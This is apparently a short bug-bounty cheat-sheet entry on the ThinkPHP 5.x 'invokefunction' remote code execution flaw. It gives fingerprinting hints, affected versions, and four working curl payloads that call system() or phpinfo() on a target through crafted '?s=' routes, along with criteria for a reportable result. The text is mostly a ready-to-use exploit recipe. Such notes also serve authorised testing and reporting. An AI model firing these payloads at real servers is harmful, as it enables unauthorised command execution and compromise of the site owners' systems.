### ThinkPHP 5.x RCE (`invokefunction`)

**Fingerprint:** PHP app, `?s=` routing in URLs, `think\` namespace in errors, `Set-Cookie: PHPSESSID`. Affected: 5.0.5–5.0.22 and 5.1.x before 5.1.31.

```bash
# Detection + RCE in one shot (5.0.x) — reflected command output = confirmed
curl -s "https://target.com/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1" | grep -i 'php version'

# RCE — run a command (5.0.x)
curl -s "https://target.com/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"

# 5.1.x variant (no index.php prefix needed; abuses filter/Request)
curl -s "https://target.com/?s=index/\think\Request/input&filter[]=system&data=id"
curl -s "https://target.com/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"
```

> **Submittable:** reflected `id`/`phpinfo()` output. **N/A:** 404/200 with no command echo (patched or non-vuln minor).

---

